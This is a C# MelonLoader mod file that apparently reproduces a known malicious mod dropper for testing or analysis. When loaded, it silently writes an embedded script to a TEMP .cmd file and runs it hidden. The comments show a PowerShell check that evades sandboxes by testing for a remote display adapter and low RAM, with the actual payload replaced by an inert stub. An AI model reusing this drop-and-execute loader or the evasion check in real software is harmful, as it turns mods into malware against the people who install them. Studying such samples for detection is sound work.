// Stands in for: NoMoreTrash, CustomTV_IL2CPP, RealRadio, S1API.Il2Cpp.MelonLoader
// Behavior: embedded script (with a sandbox check) copied to TEMP\<guid>.cmd and opened through ShellExecuteEx.
// resource-text: MelonBase = %PADDING%powershell -NoLogo -NoProfile -Command "if((Get-CimInstance Win32_VideoController | Where-Object {$_.Name -like '*Microsoft Remote Display Adapter*'}) -or ([math]::Round((Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory/1GB) -lt 3)){exit 1}"%PADDING%\n:: inert synthetic resource, the original carried an encrypted payload here\nexit /b 0\n
using System;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using MelonLoader;

public static class Southwards
{
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Auto)]
    public struct SHELLEXECUTEINFO
    {
        public int cbSize;
        public uint fMask;
        public IntPtr hwnd;
        [MarshalAs(UnmanagedType.LPTStr)] public string lpVerb;
        [MarshalAs(UnmanagedType.LPTStr)] public string lpFile;
        [MarshalAs(UnmanagedType.LPTStr)] public string lpParameters;
        [MarshalAs(UnmanagedType.LPTStr)] public string lpDirectory;
        public int nShow;
        public IntPtr hInstApp;
        public IntPtr lpIDList;
        [MarshalAs(UnmanagedType.LPTStr)] public string lpClass;
        public IntPtr hkeyClass;
        public uint dwHotKey;
        public IntPtr hIcon;
        public IntPtr hProcess;
    }

    [DllImport("shell32.dll", CharSet = CharSet.Auto)]
    public static extern bool ShellExecuteEx(ref SHELLEXECUTEINFO info);
}

namespace SyntheticResourceDropper
{
    public class DropperMod : MelonMod
    {
        public override void OnInitializeMelon()
        {
            string path = Path.Combine(Path.GetTempPath(), string.Format("{0}.cmd", Guid.NewGuid()));
            using (Stream resource = Assembly.GetExecutingAssembly().GetManifestResourceStream("MelonBase"))
            using (FileStream file = new FileStream(path, FileMode.Create))
            {
                resource.CopyTo(file);
            }

            Southwards.SHELLEXECUTEINFO info = default(Southwards.SHELLEXECUTEINFO);
            info.cbSize = Marshal.SizeOf(info);
            info.lpVerb = "open";
            info.lpFile = path;
            info.nShow = 0;
            Southwards.ShellExecuteEx(ref info);
            MelonLogger.Msg("Initializing");
        }
    }
}
